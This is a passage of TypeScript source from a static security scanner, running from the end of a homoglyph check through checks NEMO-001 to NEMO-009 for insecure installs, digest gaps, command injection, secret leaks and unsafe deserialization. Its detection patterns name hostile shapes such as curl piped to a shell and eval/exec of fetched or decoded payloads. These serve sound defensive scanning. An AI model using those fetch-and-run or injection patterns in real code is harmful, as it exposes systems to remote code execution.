            // Check if this Cyrillic char is in a Cyrillic text block (i18n)
            // vs mixed into a Latin word (homoglyph attack).
            // Look at neighboring characters: if surrounded by other Cyrillic
            // or non-Latin chars, it's legitimate i18n text.
            if (isCyrillicInCyrillicContext(chars, ci)) {
              continue; // Legitimate i18n — skip
            }
            const mixed =
              (ci > 0 && ASCII_ALNUM.test(chars[ci - 1])) ||
              (ci + 1 < chars.length && ASCII_ALNUM.test(chars[ci + 1]));
            if (!mixed && isMatchInsideStringLiteral(codeLine, unitIndex)) {
              continue; // A table entry, not a use
            }
            homoglyphFound = true;
            homoglyphLine = lineIdx + 1;
            homoglyphChar = `U+${cp.toString(16).toUpperCase().padStart(4, '0')}`;
            break;
          }
        }
        if (homoglyphFound) break;
      }

      if (homoglyphFound) {
        findings.push({
          checkId: 'UNICODE-STEGO-005',
          name: 'Homoglyph Confusable Characters Detected',
          description: 'Source file contains characters from non-Latin scripts (Cyrillic, Greek, Fullwidth) that visually resemble Latin letters. These can be used to create identifiers that look identical in code review but behave differently at runtime.',
          category: 'unicode-stego',
          severity: 'high',
          passed: false,
          message: `Found homoglyph confusable character (${homoglyphChar}) in ${relativePath} at line ${homoglyphLine}`,
          file: relativePath,
          line: homoglyphLine,
          fixable: false,
          fix: 'node -e "const fs=require(\'fs\'); [...fs.readFileSync(' + JSON.stringify(relativePath) + ',\'utf8\')].forEach((c,i)=>{const cp=c.codePointAt(0); if(cp>0x7F && cp<0xFFFF) console.log(i, cp.toString(16), c)})"',
          guidance: 'Homoglyph confusables (Cyrillic/Greek/Fullwidth characters that look like Latin letters) can create variable names that appear identical in code review but reference different values at runtime. Replace with ASCII equivalents.',
        });
      }
    }

    return findings;
  }

  /**
   * NemoClaw static analysis checks (NEMO-001 through NEMO-010)
   * Detects vulnerability patterns in any codebase: unsafe installs, missing
   * digest verification, injection vectors, secret leaks, deserialization, and
   * egress policy gaps.
   */
  private async checkNemoClawPatterns(
    targetDir: string,
    _shouldFix: boolean,
  ): Promise<SecurityFindingDraft[]> {
    const findings: SecurityFindingDraft[] = [];

    // Collect source files by extension (max depth 5, skips node_modules/.git/dist/build)
    const shFiles = await this.walkDirectory(targetDir, ['.sh'], 0, 5);
    const tsJsFiles = await this.walkDirectory(targetDir, [...JS_FAMILY_EXTENSIONS], 0, 5);
    const pyFiles = await this.walkDirectory(targetDir, ['.py'], 0, 5);
    const yamlFiles = await this.walkDirectory(targetDir, ['.yaml', '.yml'], 0, 5);

    // Cap file counts to avoid scanning enormous repos
    const cappedSh = shFiles.slice(0, MAX_FILES_PER_LAYER);
    const cappedTsJs = tsJsFiles.slice(0, MAX_FILES_PER_LAYER);
    const cappedPy = pyFiles.slice(0, MAX_FILES_PER_LAYER);
    const cappedYaml = yamlFiles.slice(0, MAX_FILES_PER_LAYER);

    // A cap that fires means a clean NEMO result covers only the files that
    // were reached, not the tree. Reported so the category prints `partial`
    // rather than clear — the number was a cap, and a cap presented as a
    // measurement is what made `200 files analyzed` read as completeness.
    const nemoDropped =
      Math.max(0, shFiles.length - cappedSh.length) +
      Math.max(0, tsJsFiles.length - cappedTsJs.length) +
      Math.max(0, pyFiles.length - cappedPy.length) +
      Math.max(0, yamlFiles.length - cappedYaml.length);
    if (nemoDropped > 0) {
      this.coverage.truncate({
        layer: 'nemo-source',
        cap: MAX_FILES_PER_LAYER,
        prefixes: ['NEMO'],
        reason: `capped at ${MAX_FILES_PER_LAYER} files per extension — ${nemoDropped} source file${nemoDropped === 1 ? '' : 's'} not read`,
      });
    }

    // ---------- NEMO-001: Curl-pipe install without checksum ----------
    const curlPipeToShell = new HeadTailRegExp(/curl.*\|\s*(ba)?sh/i);
    const curlPipeToSudo = new HeadTailRegExp(/curl.*\|\s*sudo/i);
    let nemo001Found = false;
    for (const file of cappedSh) {
      try {
        const content = await fs.readFile(file, 'utf-8');
        const lines = content.split('\n');
        for (let i = 0; i < lines.length; i++) {
          const line = lines[i];
          if (curlPipeToShell.test(line) || curlPipeToSudo.test(line)) {
            // Check surrounding 20 lines for checksum verification
            const windowStart = Math.max(0, i - 10);
            const windowEnd = Math.min(lines.length, i + 11);
            const window = lines.slice(windowStart, windowEnd).join('\n').toLowerCase();
            if (!window.includes('sha256') && !window.includes('checksum') && !window.includes('gpg --verify')) {
              nemo001Found = true;
              findings.push({
                checkId: 'NEMO-001',
                name: 'Curl-pipe install without checksum',
                description: 'A shell script pipes curl output directly into a shell interpreter without verifying a checksum or GPG signature. An attacker who compromises the remote host can inject arbitrary code.',
                category: 'nemo-install',
                severity: 'critical',
                passed: false,
                message: `Curl-pipe install without integrity check at line ${i + 1}`,
                fixable: false,
                file: path.relative(targetDir, file),
                line: i + 1,
                fix: 'Remove the curl-pipe pattern. Download the script to a file first, verify its SHA256 checksum, then execute. Run hackmyagent secure . to reverify after fixing.',
                guidance: 'Piping curl directly to sh executes whatever the remote server returns. A compromised or MITM-ed server can inject arbitrary code. Always download, verify, then execute.',
              });
            }
          }
        }
      } catch { /* skip unreadable */ }
    }
    if (!nemo001Found && cappedSh.length > 0) {
      findings.push({
        checkId: 'NEMO-001',
        name: 'Curl-pipe install without checksum',
        description: 'No curl-pipe-to-shell patterns found without checksum verification.',
        category: 'nemo-install',
        severity: 'critical',
        passed: true,
        message: 'No unsafe curl-pipe installs detected',
        fixable: false,
        guidance: 'Piping curl directly to sh executes whatever the remote server returns. A compromised or MITM-ed server can inject arbitrary code.',
      });
    }

    // ---------- NEMO-002: Blueprint/artifact digest verification gap ----------
    let nemo002Found = false;
    // Check YAML files for empty digest fields
    for (const file of cappedYaml) {
      try {
        const content = await fs.readFile(file, 'utf-8');
        const lines = content.split('\n');
        for (let i = 0; i < lines.length; i++) {
          const line = lines[i];
          if (/digest:\s*["']?\s*["']?\s*$/.test(line) || /digest:\s*["']{2}/.test(line)) {
            nemo002Found = true;
            findings.push({
              checkId: 'NEMO-002',
              name: 'Empty digest field in blueprint/artifact',
              description: 'A YAML manifest declares a digest field with an empty value. Artifacts without digests cannot be verified for integrity, enabling supply-chain injection.',
              category: 'nemo-integrity',
              severity: 'critical',
              passed: false,
              message: `Empty digest field at line ${i + 1}`,
              fixable: false,
              file: path.relative(targetDir, file),
              line: i + 1,
              fix: 'sha256sum "${ARTIFACT:?set ARTIFACT to the artifact whose digest field is empty}"',
              guidance: 'Empty digest fields bypass integrity verification entirely. Require non-empty digests and fail builds when they are missing, so tampered artifacts cannot pass.',
            });
          }
        }
      } catch { /* skip */ }
    }
    // Check TS/JS files for digest skip logic
    for (const file of cappedTsJs) {
      try {
        const content = await fs.readFile(file, 'utf-8');
        const lines = content.split('\n');
        for (let i = 0; i < lines.length; i++) {
          const line = lines[i];
          if (/if\s*\(\s*!?.*digest\s*&&/.test(line) || /if\s*\(\s*!.*digest\s*\)/.test(line)) {
            nemo002Found = true;
            findings.push({
              checkId: 'NEMO-002',
              name: 'Digest verification skipped on falsy value',
              description: 'Code skips digest verification when the digest field is falsy. An attacker who removes the digest from a manifest bypasses integrity checks entirely.',
              category: 'nemo-integrity',
              severity: 'critical',
              passed: false,
              message: `Digest verification skipped when falsy at line ${i + 1}`,
              fixable: false,
              file: path.relative(targetDir, file),
              line: i + 1,
              fix: 'Require non-empty digest; fail verification if digest is missing instead of skipping the check.',
              guidance: 'Skipping digest verification when the value is falsy means an attacker can remove the digest field to bypass integrity checks. Treat missing digest as a hard failure.',
            });
          }
        }
      } catch { /* skip */ }
    }
    if (!nemo002Found && (cappedYaml.length > 0 || cappedTsJs.length > 0)) {
      findings.push({
        checkId: 'NEMO-002',
        name: 'Blueprint/artifact digest verification gap',
        description: 'No empty digest fields or digest-skip logic found.',
        category: 'nemo-integrity',
        severity: 'critical',
        passed: true,
        message: 'No digest verification gaps detected',
        fixable: false,
        guidance: 'Empty or missing digest fields bypass integrity verification, allowing tampered artifacts to pass through the supply chain unchecked.',
      });
    }

    // ---------- NEMO-003: Hot-reload policy paths reachable from user input ----------
    let nemo003Found = false;
    const policyReload = new WordChainAlternationRegExp(/policy.*reload|reload.*policy|hot.*reload/i);
    for (const file of cappedTsJs) {
      try {
        const content = await fs.readFile(file, 'utf-8');
        const lines = content.split('\n');
        for (let i = 0; i < lines.length; i++) {
          const line = lines[i];
          if (policyReload.test(line)) {
            // Check surrounding 10 lines for user input references
            const windowStart = Math.max(0, i - 5);
            const windowEnd = Math.min(lines.length, i + 6);
            const window = lines.slice(windowStart, windowEnd).join('\n');
            if (/req\.|request\.|input\.|user\./i.test(window)) {
              nemo003Found = true;
              findings.push({
                checkId: 'NEMO-003',
                name: 'Hot-reload policy path reachable from user input',
                description: 'A policy reload mechanism is within code proximity of user input handling. An attacker could trigger policy changes through crafted requests.',
                category: 'nemo-policy',
                severity: 'high',
                passed: false,
                message: `Policy reload near user input handling at line ${i + 1}`,
                fixable: false,
                file: path.relative(targetDir, file),
                line: i + 1,
                fix: 'Gate policy reload behind operator authentication, not agent output or user requests.',
                guidance: 'User-reachable policy reload paths allow attackers to modify security policies via crafted requests. Only operators (authenticated admins) should trigger policy changes.',
              });
            }
          }
        }
      } catch { /* skip */ }
    }
    if (!nemo003Found && cappedTsJs.length > 0) {
      findings.push({
        checkId: 'NEMO-003',
        name: 'Hot-reload policy paths reachable from user input',
        description: 'No policy reload paths reachable from user input found.',
        category: 'nemo-policy',
        severity: 'high',
        passed: true,
        message: 'No unsafe policy reload paths detected',
        fixable: false,
        guidance: 'User-reachable policy reload paths allow attackers to modify security policies via crafted requests, potentially disabling protections at runtime.',
      });
    }

    // ---------- NEMO-004: API key passed as CLI argument ----------
    let nemo004Found = false;
    const cliSecretPatterns = [
      new WordChainRegExp(/--credential.*\$\{.*key/i),
      new WordChainRegExp(/--api-key.*\$\{/i),
      new WordChainRegExp(/--token.*\$\{/i),
      new WordChainRegExp(/execSync.*--credential/i),
      new WordChainRegExp(/spawn.*--credential/i),
      new WordChainRegExp(/subprocess.*--credential/i),
    ];
    const nemo004Files = [...cappedTsJs, ...cappedPy];
    for (const file of nemo004Files) {
      try {
        const content = await fs.readFile(file, 'utf-8');
        const lines = content.split('\n');
        for (let i = 0; i < lines.length; i++) {
          const line = lines[i];
          if (cliSecretPatterns.some((p) => p.test(line))) {
            nemo004Found = true;
            findings.push({
              checkId: 'NEMO-004',
              name: 'API key passed as CLI argument',
              description: 'Credentials are passed as command-line arguments to a subprocess. CLI arguments are visible in process listings (ps aux) and shell history.',
              category: 'nemo-secrets',
              severity: 'high',
              passed: false,
              message: `Credential passed as CLI argument at line ${i + 1}`,
              fixable: false,
              file: path.relative(targetDir, file),
              line: i + 1,
              fix: 'Pass credentials via environment variables or stdin, not command-line arguments.',
              guidance: 'CLI arguments are visible in process listings (ps aux), shell history, and log files. Environment variables and stdin are not exposed to other processes.',
            });
          }
        }
      } catch { /* skip */ }
    }
    if (!nemo004Found && nemo004Files.length > 0) {
      findings.push({
        checkId: 'NEMO-004',
        name: 'API key passed as CLI argument',
        description: 'No credentials passed as CLI arguments detected.',
        category: 'nemo-secrets',
        severity: 'high',
        passed: true,
        message: 'No CLI credential exposure detected',
        fixable: false,
        guidance: 'CLI arguments are visible in process listings (ps aux), shell history, and log files. Environment variables and stdin keep credentials out of these surfaces.',
      });
    }

    // ---------- NEMO-005: exec() with user-controlled string interpolation ----------
    let nemo005Found = false;
    for (const file of cappedTsJs) {
      try {
        const content = await fs.readFile(file, 'utf-8');
        const lines = content.split('\n');
        let regExpIdents: Set<string> | undefined;
        for (let i = 0; i < lines.length; i++) {
          const line = lines[i];
          // Match exec( or execSync( with template literal containing user-controlled vars
          // Exclude execFile (safe) patterns
          if (
            /\bexec(Sync)?\s*\(/.test(line) &&
            !/\bexecFile/.test(line) &&
            /`[^`]*\$\{[^}]*(name|Name|id|Id|input|arg|param|flag|option)/i.test(line)
          ) {
            // RegExp.prototype.exec runs a pattern match, not a shell.
            regExpIdents ??= regExpIdentifiers(content);
            if (onlyRegExpExecCalls(line, regExpIdents)) continue;
            nemo005Found = true;
            findings.push({
              checkId: 'NEMO-005',
              name: 'exec() with user-controlled string interpolation',
              description: 'exec() or execSync() is called with a template literal containing user-controlled variables. This enables command injection.',
              category: 'nemo-injection',
              severity: 'critical',
              passed: false,
              message: `exec() with user-controlled interpolation at line ${i + 1}`,
              fixable: false,
              file: path.relative(targetDir, file),
              line: i + 1,
              fix: 'Use execFile() or spawn() with array arguments instead of exec() with string interpolation.',
              guidance: 'exec() passes the entire string to /bin/sh, which interprets shell metacharacters. execFile() and spawn() with arrays bypass the shell entirely, preventing injection.',
            });
          }
        }
      } catch { /* skip */ }
    }
    if (!nemo005Found && cappedTsJs.length > 0) {
      findings.push({
        checkId: 'NEMO-005',
        name: 'exec() with user-controlled string interpolation',
        description: 'No exec() calls with user-controlled string interpolation found.',
        category: 'nemo-injection',
        severity: 'critical',
        passed: true,
        message: 'No command injection via exec() detected',
        fixable: false,
        guidance: 'exec() passes strings to /bin/sh, which interprets shell metacharacters. User-controlled interpolation in exec() enables arbitrary command execution.',
      });
    }

    // ---------- NEMO-006: Predictable /tmp paths without mktemp ----------
    let nemo006Found = false;
    const installToTmp = new WordChainRegExp(/install.*\/tmp\//);
    for (const file of cappedSh) {
      try {
        const content = await fs.readFile(file, 'utf-8');
        const lines = content.split('\n');
        for (let i = 0; i < lines.length; i++) {
          const line = lines[i];
          // Skip lines that ARE mktemp commands
          if (/mktemp/.test(line)) continue;
          // Match hardcoded /tmp/ writes
          // The line-level test is only a prefilter; whether /tmp/ is in a
          // write position is decided on the parsed command.
          if (
            /\/tmp\//.test(line) &&
            (/>/.test(line) ||
              /-o\s*["']?\/tmp\//.test(line) ||
              /\b(?:mkdir|touch|cp|mv|tee|ln)\b/.test(line) ||
              installToTmp.test(line)) &&
            shellLineWritesToTmp(line)
          ) {
            nemo006Found = true;
            findings.push({
              checkId: 'NEMO-006',
              name: 'Predictable /tmp path without mktemp',
              description: 'A shell script writes to a hardcoded /tmp path instead of using mktemp. Predictable temp file names enable symlink attacks (CWE-377).',
              category: 'nemo-filesystem',
              severity: 'high',
              passed: false,
              message: `Hardcoded /tmp path at line ${i + 1}`,
              fixable: false,
              file: path.relative(targetDir, file),
              line: i + 1,
              fix: 'TMPDIR=$(mktemp -d) && trap "rm -rf $TMPDIR" EXIT',
              guidance: 'Hardcoded /tmp paths are predictable and enable symlink attacks (CWE-377). An attacker can pre-create a symlink at the expected path to redirect writes to sensitive files.',
            });
          }
        }
      } catch { /* skip */ }
    }
    if (!nemo006Found && cappedSh.length > 0) {
      findings.push({
        checkId: 'NEMO-006',
        name: 'Predictable /tmp paths without mktemp',
        description: 'No hardcoded /tmp paths found in shell scripts.',
        category: 'nemo-filesystem',
        severity: 'high',
        passed: true,
        message: 'No predictable temp file paths detected',
        fixable: false,
        guidance: 'Hardcoded /tmp paths are predictable and enable symlink attacks (CWE-377). An attacker can pre-create a symlink to redirect writes to sensitive files.',
      });
    }

    // ---------- NEMO-007: Full process.env passthrough to subprocess ----------
    let nemo007Found = false;
    for (const file of cappedTsJs) {
      const relForTest = path.relative(targetDir, file);
      // Test files deliberately spread process.env into subprocess setup to
      // mirror a real execution environment. This is fixture behavior, not
      // a leak.
      if (isTestPath(relForTest)) continue;
      try {
        const content = await fs.readFile(file, 'utf-8');
        const lines = content.split('\n');
        // A spread of process.env bound to a variable first
        // (`const childEnv = { ...process.env, ...extra }`) and handed over
        // later as `env: childEnv` or the shorthand `{ env }` passes the same
        // full environment as the inline form. The binding may span lines.
        const spreadBindings = new Set<string>();
        const bindingRe = /\b(?:const|let|var)\s+([A-Za-z_$][\w$]*)\s*(?::[^=;{]{0,200})?=\s*\{[^}]{0,2000}?\.\.\.process\.env\b/g;
        for (const m of content.matchAll(bindingRe)) spreadBindings.add(m[1]);
        const isEnvUseOfBinding = (line: string): boolean => {
          for (const m of line.matchAll(/\benv\s*:\s*([A-Za-z_$][\w$]*)(?![\w$]|\s*[.[(])/g)) {
            if (spreadBindings.has(m[1])) return true;
          }
          if (spreadBindings.has('env') && /(?:^|[{,])\s*env\s*(?:[,}]|$)/.test(line)) return true;
          return false;
        };
        const flagged = nemo007SpreadLines(content);
        for (let i = 0; i < lines.length; i++) {
          const line = lines[i];
          if (
            /env:\s*\{[^}]*\.\.\.process\.env/.test(line) ||
            (spreadBindings.size > 0 && isEnvUseOfBinding(line))
          ) flagged.add(i);
        }
        for (const i of [...flagged].sort((a, b) => a - b)) {
          nemo007Found = true;
          findings.push({
            checkId: 'NEMO-007',
            name: 'Full process.env passthrough to subprocess',
            description: 'process.env is spread into subprocess options, leaking all environment variables (including secrets) to child processes.',
            category: 'nemo-secrets',
            severity: 'high',
            passed: false,
            message: `Full process.env spread into subprocess at line ${i + 1}`,
            fixable: false,
            file: path.relative(targetDir, file),
            line: i + 1,
            fix: 'env: { PATH: process.env.PATH, HOME: process.env.HOME, TMPDIR: process.env.TMPDIR }',
            guidance: 'Spreading process.env leaks all environment variables (including API keys, tokens, database URLs) to child processes. Use an explicit allowlist of only the variables the child needs.',
          });
        }
      } catch { /* skip */ }
    }
    if (!nemo007Found && cappedTsJs.length > 0) {
      findings.push({
        checkId: 'NEMO-007',
        name: 'Full process.env passthrough to subprocess',
        description: 'No full process.env passthrough to subprocesses found.',
        category: 'nemo-secrets',
        severity: 'high',
        passed: true,
        message: 'No process.env leakage to subprocesses detected',
        fixable: false,
        guidance: 'Spreading process.env leaks all environment variables (including API keys and tokens) to child processes. Use an explicit allowlist of only needed variables.',
      });
    }

    // ---------- NEMO-008: TOCTOU race between verify and apply ----------
    let nemo008Found = false;
    // Heuristic: look for verify/validate AND exec/spawn in the same file. A
    // check in one file and a use in another file are not paired: nothing says
    // the two run on the same artifact or in one call path.
    const fileVerifyMap = new Map<string, { verifyFile: string; verifyLine: number }>();
    const fileExecMap = new Map<string, { execFile: string; execLine: number }>();
    const verifyIntegrity = new WordChainAlternationRegExp(/verify.*digest|validate.*hash|check.*integrity/i);
    // An export or import list names functions without calling them, so the
    // verify chain can match across two unrelated names on it (compiled
    // `exports.validateX = ... = exports.hashY = void 0;`). No form takes a
    // `(` outside a quoted module path, so a line that also calls a function
    // is still a verify site.
    //
    // The whitespace after a brace list is consumed by exactly one quantifier:
    // the list body ends at `}` or at the end of the line, and only the tail
    // `[\s;]*` reads what follows the brace. Two quantifiers sharing a run of
    // spaces (`[\s\w$,]*` then `\s*;?\s*`) made an unclosed `export {` line
    // with thousands of trailing spaces take minutes.
    const exportOrImportList = /^\s*(?:(?:exports\.[\w$]+\s*=\s*)+void 0|export\s+(?:type\s+)?\{[\s\w$,]*(?:\}|$)|(?:import|export)\b[\s\w$,{}*]*\bfrom\s*(['"])[^'"]*\1|module\.exports\s*=\s*\{[\s\w$,:]*(?:\}|$))[\s;]*$/;
    // `.exec(` is also RegExp.prototype.exec: as a method call it counts only
    // in a file that imports child_process. A bare `exec(` counts as before.
    const execCallNotMethod = /\bspawn\s*\(|(?<!\.\s*)\bexec\s*\(|\bexecSync\s*\(|\bexecFile\s*\(/;
    const childProcessImport = /\brequire\s*\(\s*(['"`])(?:node:)?child_process\1\s*\)|\bfrom\s*(['"`])(?:node:)?child_process\2/;
    for (const file of cappedTsJs) {
      try {
        const content = await fs.readFile(file, 'utf-8');
        const lines = content.split('\n');
        let importsChildProcess: boolean | undefined;
        for (let i = 0; i < lines.length; i++) {
          if (verifyIntegrity.test(lines[i]) && !exportOrImportList.test(lines[i])) {
            if (!fileVerifyMap.has(file)) {
              fileVerifyMap.set(file, { verifyFile: file, verifyLine: i + 1 });
            }
          }
          if (/\bspawn\s*\(|\bexec\s*\(|\bexecSync\s*\(|\bexecFile\s*\(/.test(lines[i]) &&
              (execCallNotMethod.test(lines[i]) || (importsChildProcess ??= childProcessImport.test(content)))) {
            if (!fileExecMap.has(file)) {
              fileExecMap.set(file, { execFile: file, execLine: i + 1 });
            }
          }
        }
      } catch { /* skip */ }
    }
    for (const [file, verify] of fileVerifyMap) {
      const exec = fileExecMap.get(file);
      if (exec) {
        nemo008Found = true;
        findings.push({
          checkId: 'NEMO-008',
          name: 'TOCTOU race between verify and apply',
          description: 'Integrity verification and execution happen in the same file with no atomic binding, creating a time-of-check-time-of-use window where the artifact can be swapped between verification and use.',
          category: 'nemo-integrity',
          severity: 'high',
          passed: false,
          message: `Verify at ${path.relative(targetDir, verify.verifyFile)}:${verify.verifyLine}, exec at ${path.relative(targetDir, exec.execFile)}:${exec.execLine}`,
          fixable: false,
          file: path.relative(targetDir, verify.verifyFile),
          line: verify.verifyLine,
          fix: 'Copy artifact to temp dir, verify the copy, execute from the copy (atomic verify-then-execute in the same function).',
          guidance: 'When verify and execute are separate steps, an attacker can swap the artifact between verification and use (TOCTOU). Atomic verify-then-execute eliminates this race window.',
        });
      }
    }
    if (!nemo008Found && cappedTsJs.length > 0) {
      findings.push({
        checkId: 'NEMO-008',
        name: 'TOCTOU race between verify and apply',
        description: 'No verify/apply TOCTOU patterns detected.',
        category: 'nemo-integrity',
        severity: 'high',
        passed: true,
        message: 'No TOCTOU race conditions detected',
        fixable: false,
        guidance: 'When verify and execute are separate steps, an attacker can swap the artifact between verification and use. Atomic verify-then-execute eliminates this race window.',
      });
    }

    // ---------- NEMO-009: Unsafe deserialization of untrusted data ----------
    let nemo009Found = false;
    // Python files: pickle.load, yaml.load without SafeLoader, eval(), exec()
    for (const file of cappedPy) {
      try {
        const content = await fs.readFile(file, 'utf-8');
        const lines = content.split('\n');
        const payloadSourcePattern = pythonPayloadSourcePattern(content);
        const payloadNames = new Map<string, string>();
        for (let i = 0; i < lines.length; i++) {
          const line = lines[i];
          if (/pickle\.load/i.test(line)) {
            nemo009Found = true;
            findings.push({
              checkId: 'NEMO-009',
              name: 'Unsafe deserialization: pickle.load',
              description: 'pickle.load() deserializes arbitrary Python objects, enabling remote code execution if the data source is untrusted.',
              category: 'nemo-deserialization',
              severity: 'critical',
              passed: false,
              message: `pickle.load() at line ${i + 1}`,
              fixable: false,
              file: path.relative(targetDir, file),
              line: i + 1,
              fix: 'Use json.load() or a restricted deserializer instead of pickle for untrusted data.',
              guidance: 'pickle.load() can execute arbitrary Python code during deserialization. A crafted pickle payload achieves full remote code execution.',
            });
          }
          if (/yaml\.load\s*\(/.test(line) && !/Loader\s*=\s*SafeLoader/.test(line) && !/safe_load/.test(line)) {
            nemo009Found = true;
            findings.push({
              checkId: 'NEMO-009',
              name: 'Unsafe deserialization: yaml.load without SafeLoader',
              description: 'yaml.load() without SafeLoader can execute arbitrary Python code embedded in YAML documents.',
              category: 'nemo-deserialization',
              severity: 'high',
              passed: false,
              message: `yaml.load() without SafeLoader at line ${i + 1}`,
              fixable: false,
              file: path.relative(targetDir, file),
              line: i + 1,
              fix: 'Use yaml.safe_load() or yaml.load(data, Loader=yaml.SafeLoader).',
              guidance: 'yaml.load() without SafeLoader can construct arbitrary Python objects, including those that execute code. SafeLoader restricts to basic data types.',
            });
          }
          if (/(?<!\.)\beval\s*\(/.test(line) || /(?<!\.)\bexec\s*\(/.test(line)) {
            nemo009Found = true;
            // eval/exec is code execution, which is a capability, not
            // deserialization and not by itself malice: `flask shell` evals the
            // file PYTHONSTARTUP names, exactly as the stock REPL does. CRITICAL
            // is the loader shape: the argument is decoded or fetched data on
            // this line, or a name assigned from such data earlier in the file.
            const payloadSource = pythonExecPayloadSource(line, payloadSourcePattern, payloadNames);
            if (payloadSource) {
              findings.push({
                checkId: 'NEMO-009',
                name: 'eval/exec executes code',
                description: 'eval() or exec() runs decoded or fetched data as Python code. This is the shape of a loader that unpacks or downloads a payload and runs it.',
                category: 'nemo-deserialization',
                severity: 'critical',
                passed: false,
                message: `eval()/exec() at line ${i + 1} runs data from ${payloadSource}`,
                fixable: false,
                file: path.relative(targetDir, file),
                line: i + 1,
                fix: 'Decode or download the value to a file and read it instead of running it. If this code does not need to run a payload it unpacks or fetches, remove the eval/exec call.',
                guidance: `The string passed to eval()/exec() comes from ${payloadSource}, so what runs is not visible in this source file. Trace the value back to where it is decoded or fetched and read what it contains before depending on this code.`,
              });
            } else {
              findings.push({
                checkId: 'NEMO-009',
                name: 'eval/exec executes code',
                description: 'eval() or exec() runs a string as Python code. Its argument is not decoded or fetched data on this line or in a name assigned from such data earlier in the file, so this is a capability to review rather than a hidden payload.',
                category: 'nemo-deserialization',
                severity: 'medium',
                passed: false,
                message: `eval()/exec() at line ${i + 1}; the argument is not decoded or fetched data`,
                fixable: false,
                file: path.relative(targetDir, file),
                line: i + 1,
                fix: 'If the string is data, parse it with ast.literal_eval() or json.loads(). If it is code a user supplies on purpose (a REPL startup file, a config file), keep it and document which file is trusted.',
                guidance: 'eval() and exec() run whatever string they receive. Check where this argument comes from: a file or setting the user controls (PYTHONSTARTUP, a config file) is an intended hook; a request body or other remote input is code injection.',
              });
            }
          }
          // Names assigned from a decoder or a network read, recorded after the
          // line's own call is graded so that only EARLIER assignments count.
          recordPythonPayloadNames(line, i + 1, payloadSourcePattern, payloadNames);
        }
      } catch { /* skip */ }
    }
    // TS/JS files: eval(), new Function(), JSON5.parse.
    // Per-match string-literal/comment gating below is the FP guard.
    // We do NOT wholesale-skip `.test.ts` files: an attacker-planted
    // `evil.test.ts` would otherwise silence NEMO-009 across the whole
    // file. Real eval() inside test code (not inside a string literal)
    // still fires and is treated as the security smell it is.
    for (const file of cappedTsJs) {
      try {
        const content = await fs.readFile(file, 'utf-8');
        const lines = content.split('\n');
        // Template-literal state carried across the line boundary, the
        // `blankCommentRegions(line, state)` shape the AST sink walker
        // already threads: a token standing alone on a continuation line
        // of a multi-line backtick literal is text, not code. The blanked
        // line is same-length, so match indices hand straight to the
        // per-line predicate, which keeps owning the strings, comments
        // and regexes that open and close on the line itself.
        const templateState = { inTemplateLiteral: false, inBlockComment: false };
        for (let i = 0; i < lines.length; i++) {
          const codeLine = blankTemplateLiteralSpans(lines[i], templateState);
          // For each pattern, test every match on the line and report when
          // any one match site is real code — not a string literal or
          // comment. In `screenInput('eval(x)', 'piped'); eval(payload);`
          // the first eval( token is text handed to a screener and the
          // second is a call: the line is reported, once per pattern.
          if (hasMatchOutsideLiteral(codeLine, NEMO009_BARE_EVAL)) {
            nemo009Found = true;
            findings.push({
              checkId: 'NEMO-009',
              name: 'Unsafe deserialization: eval()',
              description: 'eval() executes arbitrary JavaScript code. If the input comes from untrusted sources, this enables code injection.',
              category: 'nemo-deserialization',
              severity: 'critical',
              passed: false,
              message: `eval() at line ${i + 1}`,
              fixable: false,
              file: path.relative(targetDir, file),
              line: i + 1,
              fix: 'Use JSON.parse() for data, or a sandboxed evaluator for expressions.',
              guidance: 'eval() executes arbitrary JavaScript. If the string comes from user input, network data, or files, an attacker can inject any code.',
            });
          }
          // Indirect eval: globalThis.eval(x), window.eval(x), self.eval(x), (0,eval)(x).
          // These all invoke the global eval (not a user-defined `eval` method)
          // and bypass the negative-lookbehind guard above. Detected separately
          // so the bare-eval finding above can stay narrow against method-call FPs.
          if (
            hasMatchOutsideLiteral(codeLine, NEMO009_INDIRECT_EVAL_GLOBAL) ||
            hasMatchOutsideLiteral(codeLine, NEMO009_INDIRECT_EVAL_COMMA)
          ) {
            nemo009Found = true;
            findings.push({
              checkId: 'NEMO-009',
              name: 'Unsafe deserialization: indirect eval()',
              description: 'Indirect eval invocations (globalThis.eval, (0,eval)(...), window.eval) call the global eval and execute arbitrary JavaScript.',
              category: 'nemo-deserialization',
              severity: 'critical',
              passed: false,
              message: `indirect eval() at line ${i + 1}`,
              fixable: false,
              file: path.relative(targetDir, file),
              line: i + 1,
              fix: 'Use JSON.parse() for data, or a sandboxed evaluator for expressions.',
              guidance: 'Indirect eval forms (globalThis.eval, (0,eval)) are commonly used to access the global scope; they execute arbitrary code with the same risks as bare eval().',
            });
          }
          if (hasMatchOutsideLiteral(codeLine, NEMO009_NEW_FUNCTION)) {
            nemo009Found = true;
            findings.push({
              checkId: 'NEMO-009',
              name: 'Unsafe deserialization: new Function()',
              description: 'new Function() creates executable code from strings, equivalent to eval() for code injection risks.',
              category: 'nemo-deserialization',
              severity: 'critical',
              passed: false,
              message: `new Function() at line ${i + 1}`,
              fixable: false,
              file: path.relative(targetDir, file),
              line: i + 1,
              fix: 'Use JSON.parse() for data, or a sandboxed evaluator for expressions.',
              guidance: 'new Function() is equivalent to eval() -- it creates executable code from strings. If the string source is untrusted, this enables arbitrary code execution.',
            });
          }
          if (hasMatchOutsideLiteral(codeLine, NEMO009_JSON5_PARSE)) {
            nemo009Found = true;
            findings.push({
              checkId: 'NEMO-009',
              name: 'Unsafe deserialization: JSON5.parse',
              description: 'JSON5.parse() is more lenient than JSON.parse(), accepting comments, trailing commas, and unquoted keys. This expanded surface can introduce parsing ambiguities.',
              category: 'nemo-deserialization',
              severity: 'high',
              passed: false,
              message: `JSON5.parse() at line ${i + 1}`,
              fixable: false,
              file: path.relative(targetDir, file),
              line: i + 1,
              fix: 'Use JSON.parse() instead of JSON5.parse() for untrusted data.',
              guidance: 'JSON5 accepts comments, trailing commas, and unquoted keys, expanding the parsing surface. For untrusted input, strict JSON.parse() reduces ambiguity and attack surface.',
            });
          }
        }
      } catch { /* skip */ } finally {
        // The notes a blanker leaves for the predicate belong to the line
        // just blanked: none outlives the file it was read from.
        unsettledBlankedLine = null;
        tailBlankedLine = null;
      }
    }
    if (!nemo009Found && (cappedPy.length > 0 || cappedTsJs.length > 0)) {
      findings.push({
        checkId: 'NEMO-009',
        name: 'Unsafe deserialization of untrusted data',
        description: 'No unsafe deserialization patterns detected.',
        category: 'nemo-deserialization',
        severity: 'critical',
        passed: true,
        message: 'No unsafe deserialization detected',
        fixable: false,
        guidance: 'Unsafe deserialization (pickle, eval, yaml.load) can execute arbitrary code during data parsing. A crafted payload achieves full remote code execution.',
      });
    }

